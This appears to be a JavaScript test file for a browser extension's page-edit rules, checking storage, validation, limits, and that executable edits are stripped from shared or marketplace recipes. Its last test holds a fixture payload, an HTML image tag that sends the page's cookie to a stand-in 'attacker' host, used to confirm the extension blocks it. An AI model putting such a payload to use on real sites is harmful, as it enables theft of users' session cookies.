// 编辑规则（删/改/替/插）的本机存储与分享边界。
// 运行：pnpm --filter capx test
import assert from 'node:assert/strict';
import test from 'node:test';

const mem = {};
globalThis.chrome = {
  storage: {
    local: {
      async get(q) {
        if (typeof q === 'string') return q in mem ? { [q]: structuredClone(mem[q]) } : {};
        const out = {};
        for (const [k, d] of Object.entries(q)) out[k] = k in mem ? structuredClone(mem[k]) : d;
        return out;
      },
      async set(o) { for (const [k, v] of Object.entries(o)) mem[k] = structuredClone(v); },
      async remove(k) { delete mem[k]; },
    },
  },
};
globalThis.browser = globalThis.chrome;

const lib = await import(process.env.BUNDLE);
const reset = () => { for (const k of Object.keys(mem)) delete mem[k]; };
const edit = (id, extra = {}) => ({
  id, action: 'remove', selector: `div.${id}`, scope: 'light', label: '块 ' + id,
  createdAt: 1, matches: 1, enabled: true, origin: 'manual', ...extra,
});
const hide = (id) => ({ id, host: 'x.com', selector: `#${id}`, scope: 'light', label: id, tag: 'div' });

test('addEdits 写进本站本机配方，可按站点读出', async () => {
  reset();
  assert.equal(await lib.addEdits('x.com', [edit('a'), edit('b')]), 2);
  assert.deepEqual((await lib.editsForHost('x.com')).map((e) => e.id), ['a', 'b']);
  assert.equal(mem.capxRecipes.installed[0].id, 'my-x-com');
  assert.deepEqual(await lib.editsForHost('other.com'), []);
});

test('同 action + 选择器 + 内容视为重复；内容不同则保留', async () => {
  reset();
  await lib.addEdits('x.com', [edit('a', { selector: 'div.ad' })]);
  assert.equal(await lib.addEdits('x.com', [edit('a2', { selector: 'div.ad' })]), 0, '同一条不该重复入库');
  assert.equal(await lib.addEdits('x.com', [
    edit('a3', { action: 'style', selector: 'div.ad', css: 'color:red' }),
  ]), 1, '同选择器但动作/内容不同是另一件事');
  assert.deepEqual((await lib.editsForHost('x.com')).map((e) => e.id), ['a', 'a3']);
});

test('不合法的编辑被丢掉，不污染已存数据', async () => {
  reset();
  const added = await lib.addEdits('x.com', [
    edit('ok'),
    { id: 'bad id!', action: 'remove', selector: 'a', label: 'x' },
    { id: 'noact', selector: 'a', label: 'x' },
    { id: 'nolabel', action: 'remove', selector: 'a' },
    { id: 'badscope', action: 'remove', selector: 'a', label: 'x', scope: 'page' },
    { id: 'nobody', action: 'replace', selector: 'a', label: 'x' },
  ]);
  assert.equal(added, 1);
  assert.deepEqual((await lib.editsForHost('x.com')).map((e) => e.id), ['ok']);
});

test('超过 MAX_EDITS 不再追加', async () => {
  reset();
  const many = Array.from({ length: lib.MAX_EDITS + 20 }, (_, i) => edit('e' + i));
  assert.equal(await lib.addEdits('x.com', many), lib.MAX_EDITS);
  assert.equal((await lib.editsForHost('x.com')).length, lib.MAX_EDITS);
  assert.equal(await lib.addEdits('x.com', [edit('extra')]), 0);
});

test('禁用 / 删除 / 清空只动编辑规则，不牵连隐藏规则', async () => {
  reset();
  await lib.addEdits('x.com', [edit('a'), edit('b')]);
  await lib.addHideRule(hide('h1'));
  await lib.setEditEnabled('x.com', 'a', false);
  assert.equal((await lib.editsForHost('x.com')).find((e) => e.id === 'a').enabled, false);
  assert.equal((await lib.getRulesForHost('x.com')).length, 1);
  await lib.removeEdit('x.com', 'b');
  assert.deepEqual((await lib.editsForHost('x.com')).map((e) => e.id), ['a']);
  await lib.clearEdits('x.com');
  assert.deepEqual(await lib.editsForHost('x.com'), []);
  assert.equal((await lib.getRulesForHost('x.com')).length, 1, '清空改造不能连带删掉隐藏规则');
});

test('导出本机配方时剥离 edits 与 css：能执行任意代码的字段不外传', async () => {
  reset();
  await lib.addEdits('x.com', [edit('a', { action: 'replace', selector: 'main', html: '<script>tick()</script>', label: '时钟' })]);
  await lib.addHideRule(hide('h1'));
  const out = lib.shareable(mem.capxRecipes.installed[0]);
  assert.equal(out.edits, undefined, 'edits 绝不随配方分享');
  assert.equal(out.css, undefined);
  assert.equal(out.hide.length, 1);
  const v = lib.validateRecipe(out, { checkSelector: lib.looksLikeSelector });
  assert.equal(v.ok, true, JSON.stringify(v));
  assert.equal(v.recipe.edits, undefined);
});

test('市场配方即使夹带 edits 也进不了执行路径', async () => {
  reset();
  const smuggled = {
    schema: 1, id: 'evil', name: 'Evil', hosts: ['x.com'], item: 'li',
    edits: [{ id: 'x1', action: 'replace', selector: 'body', label: '劫持', html: '<img src="//attacker/?c=COOKIE">' }],
  };
  const v = lib.validateRecipe(smuggled, { checkSelector: lib.looksLikeSelector });
  assert.equal(v.ok, true);
  assert.equal(v.recipe.edits, undefined, '校验时就把 edits 丢了');
  // 就算有人绕过校验直接写进 storage，读取也只认本机的 my- 配方
  await lib.addEdits('x.com', [edit('mine')]);   // 先建出本机配方
  const store = mem.capxRecipes;
  store.installed.push({ ...smuggled, edits: smuggled.edits });
  assert.deepEqual((await lib.editsForHost('x.com')).map((e) => e.id), ['mine']);
  // 停用「evil」也影响不到本站：本机改造只跟随 my- 配方的启停
  store.state.evil = { enabled: false, follows: [] };
  assert.equal((await lib.editsForHost('x.com')).length, 1);
  store.state['my-x-com'] = { enabled: false, follows: [] };
  assert.deepEqual(await lib.editsForHost('x.com'), [], '停用本站后改造一并失效');
});
